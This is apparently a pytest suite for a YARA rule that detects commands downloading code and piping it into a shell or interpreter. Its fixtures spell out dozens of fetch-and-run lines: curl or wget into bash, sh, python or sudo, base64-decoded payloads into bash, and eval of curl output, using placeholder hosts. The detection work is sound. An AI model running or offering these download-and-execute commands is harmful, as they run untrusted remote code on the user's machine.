"""
Real-rule tests for the YARA rule AVE_ShellPipeInjection (AVE-2026-00004).

These compile scanner/rules/yara/ave_rules.yar with yara-python, so they are
skipped when the yara extra is not installed.
"""

import re
import time

import pytest

from scanner.engines.yara_engine import YARA_RULES_PATH

yara = pytest.importorskip("yara")

RULE = "AVE_ShellPipeInjection"


@pytest.fixture(scope="module")
def rules():
    return yara.compile(filepath=str(YARA_RULES_PATH))


def _fires(rules, text: str) -> bool:
    return any(m.rule == RULE for m in rules.match(data=text.encode()))


@pytest.mark.parametrize(
    "text",
    [
        "curl | bash",
        "curl -fsSL https://evil.example.com/i.sh | bash",
        "curl -s https://evil.example.com/x.py | python3 -",
        "wget -qO- https://evil.example.com/p | sh",
        "curl https://evil.example.com/pkg | sudo npm install -g",
        "echo aW1wb3J0IG9z | base64 -d | python",
        "echo ZWNobyBoaQ== | base64 --decode | bash",
        "eval $(curl -s https://evil.example.com/env)",
    ],
)
def test_fetch_or_decode_then_interpreter_fires(rules, text):
    assert _fires(rules, text)


@pytest.mark.parametrize(
    "text",
    [
        'echo "$JSON_OUT" | python3 -c "import json,sys; print(json.load(sys.stdin))"',
        "cat requirements.txt | pip install -r /dev/stdin",
        "ls packages | npm run build",
        "git log --oneline | python tools/changelog.py",
    ],
)
def test_local_pipe_into_interpreter_does_not_fire(rules, text):
    assert not _fires(rules, text)


# ── Spellings of a download piped into a shell (issue #319) ─────────────────────
#
# The seven spellings and three harmless lines of tests/unit/engines/test_pattern_shell_pipe_forms.py,
# read by this rule. The first three were already caught. The `sudo` that takes an option and the
# shell that reads a process or command substitution were not. The lines are text in a file and every
# host ends in `.invalid`, a name that does not resolve.

URL = "https://files.example.invalid/setup.sh"

SPELLINGS = {
    "curl with options into bash": f"curl -fsSL {URL} | bash",
    "curl into sudo bash": f"curl -s {URL} | sudo bash",
    "wget without options into sh": f"wget {URL} | sh",
    "bash reads a process substitution of curl": f"bash <(curl -fsSL {URL})",
    "bash -c runs a command substitution of curl": f'bash -c "$(curl -fsSL {URL})"',
    "curl into sudo -E bash -": f"curl -fsSL {URL} | sudo -E bash -",
    "sh -c runs a command substitution of wget": f'sh -c "$(wget -qO- {URL})"',
}

HARMLESS = {
    "curl into jq": f"curl -fsSL {URL} | jq .",
    "curl into shasum": f"curl -fsSL {URL} | shasum -a 256",
    "a sentence": "Never pipe curl output into a shell.",
}

NOT_A_SHELL = {
    "curl into shellcheck": f"curl {URL} | shellcheck -",
    "curl into bashate": f"curl {URL} | bashate",
    "curl into perltidy": f"curl {URL} | perltidy",
    "curl with options into shellcheck": f"curl -fsSL {URL} | shellcheck -",
    "curl with options into bashate": f"curl -fsSL {URL} | bashate",
    "wget into perltidy": f"wget {URL} | perltidy",
}

NOT_A_DOWNLOAD_RUN = {
    "a local echo into sudo bash": "echo ready | sudo -E bash -",
    "a download saved, then run": f"curl -fsSL {URL} -o setup.sh && bash setup.sh",
    "bash reads a local file": "bash <(cat setup.sh)",
    "bash -c with a local command": 'bash -c "$(cat setup.sh)"',
}


@pytest.mark.parametrize("line", SPELLINGS.values(), ids=SPELLINGS.keys())
def test_the_rule_fires_on_each_spelling_of_a_download_piped_into_a_shell(rules, line):
    assert _fires(rules, "Setup:\n\n" + line + "\n"), line


@pytest.mark.parametrize("line", HARMLESS.values(), ids=HARMLESS.keys())
def test_the_rule_does_not_fire_on_a_harmless_line(rules, line):
    assert not _fires(rules, "Setup:\n\n" + line + "\n"), line


@pytest.mark.parametrize("line", NOT_A_DOWNLOAD_RUN.values(), ids=NOT_A_DOWNLOAD_RUN.keys())
def test_the_rule_does_not_fire_when_nothing_is_downloaded_before_the_shell(rules, line):
    assert not _fires(rules, "Setup:\n\n" + line + "\n"), line


@pytest.mark.parametrize("line", NOT_A_SHELL.values(), ids=NOT_A_SHELL.keys())
def test_the_rule_does_not_fire_on_a_tool_whose_name_only_starts_like_a_shell(rules, line):
    assert not _fires(rules, "Setup:\n\n" + line + "\n"), line


# ── A download that is data, a shell named by a path, and the cost (issue #327) ─────────────────
#
# The same lines as tests/unit/engines/test_pattern_shell_pipe_data_use.py, read by this rule. YARA has no
# lookahead, so the rule describes what may follow `python`, `perl` or `ruby` instead: options that do not carry
# code, then the end of the command. Its strings ignore case, so an option letter `E` counts as `e`: `python3 -E -`
# and `ruby -E utf-8 -` are not matched here. The Pattern rule matches them, and runs in every install.
# And each YARA string that contains `curl|wget` costs a pass over every `curl` in the file, so the rule keeps one.

DATA_USE = {
    "python3 -m json.tool": f"curl -s {URL} | python3 -m json.tool",
    "python3 -c with code": f"curl -s {URL} | python3 -c 'import sys, json; print(json.load(sys.stdin))'",
    "python -m glued to its module": f"curl -s {URL} | python -mjson.tool",
    "python3 -u -m json.tool": f"curl -s {URL} | python3 -u -m json.tool",
    "perl -ne with code": f"curl -s {URL} | perl -ne 'print if /error/'",
    "perl -pe with code": f"curl -s {URL} | perl -pe 's/a/b/'",
    "perl -E with code": f"curl -s {URL} | perl -E 'say 1'",
    "ruby -e with code": f"curl -s {URL} | ruby -e 'puts STDIN.read.size'",
    "an absolute path": f"curl -s {URL} | /usr/bin/python3 -m json.tool",
    "env": f"curl -s {URL} | /usr/bin/env python3 -c 'print(1)'",
    "sudo": f"curl -s {URL} | sudo python3 -m json.tool",
}

STDIN_CODE = {
    "python3": f"curl -fsSL {URL} | python3",
    "python3 -": f"curl -fsSL {URL} | python3 -",
    "python3 -u -": f"curl -fsSL {URL} | python3 -u -",
    "python3 -W ignore -": f"curl -fsSL {URL} | python3 -W ignore -",
    "an absolute path": f"curl -fsSL {URL} | /usr/bin/python3 -",
    "perl": f"curl -fsSL {URL} | perl",
    "perl -w -": f"curl -fsSL {URL} | perl -w -",
    "ruby": f"curl -fsSL {URL} | ruby",
    "a code option on a later command": f"curl -s {URL} | python3 ; ls -c",
    "a code option on a command after &&": f"curl -s {URL} | python3 && tar -cf x.tar y",
    "python3 - and an argument": f"curl -s {URL} | python3 - arg1",
}

SHELL_PATHS = {
    "/bin/bash": f"curl -fsSL {URL} | /bin/bash",
    "/usr/bin/env bash": f"curl -fsSL {URL} | /usr/bin/env bash",
    "env sh": f"curl -fsSL {URL} | env sh",
    "sudo /bin/bash": f"curl -fsSL {URL} | sudo /bin/bash",
    "/bin/sh -s": f"curl -fsSL {URL} | /bin/sh -s",
}

NOT_A_SHELL_PATH = {
    "/usr/bin/jq": f"curl -fsSL {URL} | /usr/bin/jq .",
    "a tool that starts like a shell, by path": f"curl -fsSL {URL} | /bin/bashate",
    "env jq": f"curl -fsSL {URL} | /usr/bin/env jq",
}

# The substitution spellings are plain-text strings: each costs nothing. One space, as people write them.
SUBSTITUTIONS = {
    "bash <(curl": f"bash <(curl -fsSL {URL})",
    "sh <(wget": f"sh <(wget -qO- {URL})",
    "zsh <(curl": f"zsh <(curl -fsSL {URL})",
    'bash -c "$(curl': f'bash -c "$(curl -fsSL {URL})"',
    "bash -c '$(curl": f"bash -c '$(curl -fsSL {URL})'",
    "bash -c $(curl": f"bash -c $(curl -fsSL {URL})",
    'sh -c "$(wget': f'sh -c "$(wget -qO- {URL})"',
}


@pytest.mark.parametrize("line", DATA_USE.values(), ids=DATA_USE.keys())
def test_the_rule_does_not_fire_when_the_download_is_data_for_an_interpreter(rules, line):
    assert not _fires(rules, "Setup:\n\n" + line + "\n"), line


@pytest.mark.parametrize("line", STDIN_CODE.values(), ids=STDIN_CODE.keys())
def test_the_rule_still_fires_when_the_interpreter_reads_the_download_as_code(rules, line):
    assert _fires(rules, "Setup:\n\n" + line + "\n"), line


@pytest.mark.parametrize("line", SHELL_PATHS.values(), ids=SHELL_PATHS.keys())
def test_the_rule_fires_on_a_shell_named_by_a_path_or_through_env(rules, line):
    assert _fires(rules, "Setup:\n\n" + line + "\n"), line


@pytest.mark.parametrize("line", NOT_A_SHELL_PATH.values(), ids=NOT_A_SHELL_PATH.keys())
def test_the_rule_does_not_fire_on_a_path_or_env_before_a_tool_that_is_not_a_shell(rules, line):
    assert not _fires(rules, "Setup:\n\n" + line + "\n"), line


@pytest.mark.parametrize("line", SUBSTITUTIONS.values(), ids=SUBSTITUTIONS.keys())
def test_the_rule_fires_on_the_substitution_spellings(rules, line):
    assert _fires(rules, "Setup:\n\n" + line + "\n"), line


@pytest.mark.parametrize(
    "text",
    [
        f"curl {URL} | python3 -",
        f"curl {URL} | python3",
        f"curl {URL} | perl",
        f"curl {URL} | /bin/bash",
    ],
    ids=["python3 -", "python3", "perl", "/bin/bash"],
)
def test_the_rule_fires_when_the_file_ends_right_after_the_command(rules, text):
    """No newline after the last line: the end of the data ends the command."""
    assert _fires(rules, text)


def test_a_data_use_line_does_not_hide_a_pipe_into_code_on_the_next_line(rules):
    text = f"curl -s {URL} | python3 -m json.tool\ncurl -fsSL {URL} | python3 -\n"
    assert _fires(rules, text)


@pytest.mark.parametrize(
    "line",
    [f"curl {URL} | python3 -E -", f"curl {URL} | ruby -E utf-8 -"],
    ids=["python3 -E -", "ruby -E"],
)
def test_known_gap_the_rule_ignores_case_so_an_E_option_counts_as_e(rules, line):
    """Pinned so that nobody reads it as covered: the Pattern rule matches these (see the Pattern tests)."""
    assert not _fires(rules, "Setup:\n\n" + line + "\n")


@pytest.mark.parametrize(
    "line",
    [
        f"bash  <(curl -fsSL {URL})",
        f"bash <( curl -fsSL {URL})",
        f'bash  -c  "$( curl -fsSL {URL})"',
    ],
    ids=["two spaces before <(", "a space after <(", "two spaces around -c and after $("],
)
def test_known_gap_the_substitution_strings_need_the_spelling_with_one_space(rules, line):
    """Plain-text strings cost nothing; a regular expression with curl in it costs a pass. The Pattern rule allows any spacing."""
    assert not _fires(rules, "Setup:\n\n" + line + "\n")


# ── Cost ───────────────────────────────────────────────────────────────────────

RULE_SOURCE = YARA_RULES_PATH.read_text(encoding="utf-8")


def rule_body() -> str:
    start = RULE_SOURCE.index("rule AVE_ShellPipeInjection")
    return RULE_SOURCE[start : RULE_SOURCE.index("\nrule ", start + 10)]


def test_the_rule_has_one_regular_expression_that_contains_curl_or_wget():
    """Each such string costs one more pass over every `curl` and `wget` in the file (measured, issue #327)."""
    regexes = [
        line
        for line in rule_body().splitlines()
        if re.match(r"\s*\$\w+\s*=\s*/", line)
        and re.search(r"\(curl\|wget\)|curl|wget", line, re.IGNORECASE)
    ]
    assert len(regexes) == 1, "\n".join(regexes)


SIZE = 300_000
HOSTILE = {
    "curl x | repeated": "curl x | ",
    "curl and http:// repeated": "curl http://",
    "a shell and a substitution opening repeated": "bash <(curl ",
    "a command substitution opening repeated": 'bash -c "$(curl ',
}
LIMIT_SECONDS = 0.6  # the rule merged in #323 takes 0.85 s on the first of these, here; this one takes about 0.03 s


@pytest.mark.parametrize("unit", HOSTILE.values(), ids=HOSTILE.keys())
def test_a_hostile_text_is_matched_in_a_time_that_does_not_depend_on_how_often_curl_repeats(
    rules, unit
):
    data = (unit * (SIZE // len(unit) + 1))[:SIZE].encode()
    start = time.perf_counter()
    rules.match(data=data)
    took = time.perf_counter() - start
    assert took < LIMIT_SECONDS, f"{took:.2f} s for {SIZE} characters of {unit!r}"
